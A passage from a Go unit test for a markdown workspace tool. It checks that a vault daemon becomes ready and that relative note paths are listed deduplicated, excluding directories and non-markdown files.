		if err := os.WriteFile(bPath, []byte("# Beta\n"), 0o600); err != nil {
			t.Fatal(err)
		}
		daemon, err := workspace.AcquireVaultDaemon(dir)
		if err != nil {
			t.Fatal(err)
		}
		t.Cleanup(func() { workspace.ReleaseVaultDaemon(dir) })
		ctx, cancel := context.WithTimeout(context.Background(), 5*time.Second)
		defer cancel()
		if err := daemon.WaitReady(ctx); err != nil {
			t.Fatal(err)
		}
		if snap := daemon.Snapshot(); snap == nil || !snap.Ready {
			t.Fatalf("expected Ready snapshot after WaitReady, got %+v", snap)
		}

		state := newModel()
		t.Cleanup(state.shutdownBackground)
		state.session.Root = dir
		unindexedPath := filepath.Join(dir, "alpha-new.md")
		state.session.Nodes = []workspace.Node{
			{Path: bPath},
			{Path: unindexedPath},
			{Path: unindexedPath},
			{Path: filepath.Join(dir, "subdir"), Dir: true},
			{Path: filepath.Join(dir, "ignore.txt")},
		}
		got := workspace.NoteRelatives(state.session.Root, state.session.Nodes)
		want := []string{"alpha-new.md", "beta.md"}
		if !slices.Equal(got, want) {
			t.Fatalf("workspaceMarkdownRelatives() = %v, want %v", got, want)
		}
	})
}
